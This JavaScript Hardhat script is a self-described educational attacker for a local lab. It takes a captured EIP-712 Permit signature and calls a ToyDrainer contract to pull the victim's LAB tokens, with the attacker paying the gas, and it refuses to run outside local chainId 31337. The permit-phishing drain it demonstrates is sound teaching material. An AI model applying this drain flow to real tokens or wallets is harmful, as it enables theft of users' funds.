/**
 * ============================================================================
 * WARNING: EDUCATIONAL TOY ATTACKER SCRIPT — LOCAL TEACHING ONLY!
 * ============================================================================
 * - Works ONLY on the local Hardhat test chain (chainId 31337).
 * - Uses Hardhat's built-in public test account #1 as the toy attacker.
 * - Reads the captured EIP-712 Permit signature from either:
 *     1. Environment variable PERMIT_JSON='{"owner":...,"value":...,"deadline":...,"v":...,"r":...,"s":...}'
 *     2. Local file scripts/captured-permit.json (auto-saved by Lab 2 Vulnerable Mode)
 * - Calls ToyDrainer.pullWithPermit() so the attacker pays gas and drains the
 *   victim's LAB tokens even though the victim NEVER signed a gas transaction.
 * - NEVER use against real users or real networks.
 *
 * Run from /contracts-project:
 *   npx hardhat run scripts/attacker-permit.js --network localhost
 * ============================================================================
 */

const fs = require("fs");
const path = require("path");
const hre = require("hardhat");

function loadCapturedPermit() {
  if (process.env.PERMIT_JSON) {
    return {
      source: "PERMIT_JSON environment variable",
      data: JSON.parse(process.env.PERMIT_JSON),
    };
  }

  const filePath = path.resolve(__dirname, "captured-permit.json");
  if (!fs.existsSync(filePath)) {
    throw new Error(
      `No captured permit found at ${filePath}.\n` +
        'Sign the Vulnerable Mode Permit in Lab 2 first (or pass PERMIT_JSON=\'{"owner":...}\').'
    );
  }

  return {
    source: filePath,
    data: JSON.parse(fs.readFileSync(filePath, "utf8")),
  };
}

async function main() {
  // Safety check: refuse to run anywhere except local Hardhat chainId 31337
  const network = await hre.ethers.provider.getNetwork();
  if (network.chainId !== 31337n) {
    throw new Error(
      `SAFETY STOP: Refusing to run on chainId ${network.chainId}. Local chainId 31337 ONLY.`
    );
  }

  const contractsPath = path.resolve(
    __dirname,
    "../../frontend/src/contracts.json"
  );
  if (!fs.existsSync(contractsPath)) {
    throw new Error(
      'Missing frontend/src/contracts.json. Run "npm run deploy" first.'
    );
  }

  const contracts = JSON.parse(fs.readFileSync(contractsPath, "utf8"));
  const tokenAddress = contracts?.LabToken?.address;
  const drainerAddress = contracts?.ToyDrainer?.address;

  if (!tokenAddress || !drainerAddress) {
    throw new Error(
      'LabToken or ToyDrainer address missing in contracts.json. Run "npm run deploy".'
    );
  }

  const { source, data: permit } = loadCapturedPermit();

  // Hardhat built-in public test account #1 = toy attacker (pays the gas!)
  const [, attacker] = await hre.ethers.getSigners();
  const victimAddress = hre.ethers.getAddress(permit.owner);
  const value = BigInt(permit.value);
  const deadline = BigInt(permit.deadline);
  const v = Number(permit.v);
  const r = permit.r;
  const s = permit.s;

  const labToken = await hre.ethers.getContractAt("LabToken", tokenAddress);
  const toyDrainer = await hre.ethers.getContractAt("ToyDrainer", drainerAddress);

  const balanceBefore = await labToken.balanceOf(victimAddress);
  const drainerBefore = await labToken.balanceOf(drainerAddress);

  console.log("\n=== EDUCATIONAL TOY PERMIT ATTACKER (LOCAL CHAIN 31337 ONLY) ===");
  console.log("Loaded permit from:   ", source);
  console.log("Attacker (Hardhat #1):", attacker.address, "(pays gas!)");
  console.log("Victim (Permit owner):", victimAddress, "(paid 0 gas!)");
  console.log("Permit spender:       ", permit.spender || drainerAddress);
  console.log(
    "Permit value:         ",
    value >= 10n ** 30n
      ? "UNLIMITED (MaxUint256)"
      : `${hre.ethers.formatUnits(value, 18)} LAB`
  );
  console.log(
    "Permit deadline:      ",
    `${deadline.toString()} (${new Date(Number(deadline) * 1000).toISOString()})`
  );
  console.log("----------------------------------------------------------------");
  console.log(
    "Victim LAB balance BEFORE:    ",
    hre.ethers.formatUnits(balanceBefore, 18),
    "LAB"
  );
  console.log(
    "ToyDrainer LAB balance BEFORE:",
    hre.ethers.formatUnits(drainerBefore, 18),
    "LAB"
  );
  console.log("----------------------------------------------------------------");

  if (balanceBefore === 0n) {
    console.log(
      'TIP: Victim currently has 0 LAB. Click "Claim 1,000 LAB" in the app before running this script.'
    );
    return;
  }

  console.log("Submitting captured Permit signature to ToyDrainer.pullWithPermit()...");

  try {
    // VULNERABLE: The attacker submits the victim's off-chain EIP-712 Permit signature
    // on-chain, sets ToyDrainer's allowance, and drains the tokens in a single transaction!
    const tx = await toyDrainer
      .connect(attacker)
      .pullWithPermit(tokenAddress, victimAddress, value, deadline, v, r, s);
    const receipt = await tx.wait();

    const balanceAfter = await labToken.balanceOf(victimAddress);
    const drainerAfter = await labToken.balanceOf(drainerAddress);

    console.log("\nPERMIT ATTACK SUCCEEDED!");
    console.log("Transaction hash:            ", receipt.hash);
    console.log(
      "Victim LAB balance AFTER:    ",
      hre.ethers.formatUnits(balanceAfter, 18),
      "LAB"
    );
    console.log(
      "ToyDrainer LAB balance AFTER:",
      hre.ethers.formatUnits(drainerAfter, 18),
      "LAB"
    );
    console.log(
      "\nEven though the victim saw NO gas prompt when signing, the attacker paid"
    );
    console.log(
      "gas to submit permit() + transferFrom() and drained the victim's LAB tokens."
    );
  } catch (err) {
    console.log("\nPERMIT ATTACK BLOCKED (Transaction Reverted)!");
    console.log(
      "Reason:",
      err?.shortMessage || err?.message || "Invalid, expired, or already-used Permit signature"
    );
    console.log(
      "This happens if the signature was already used (nonce incremented), expired, or signed for a different spender."
    );
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
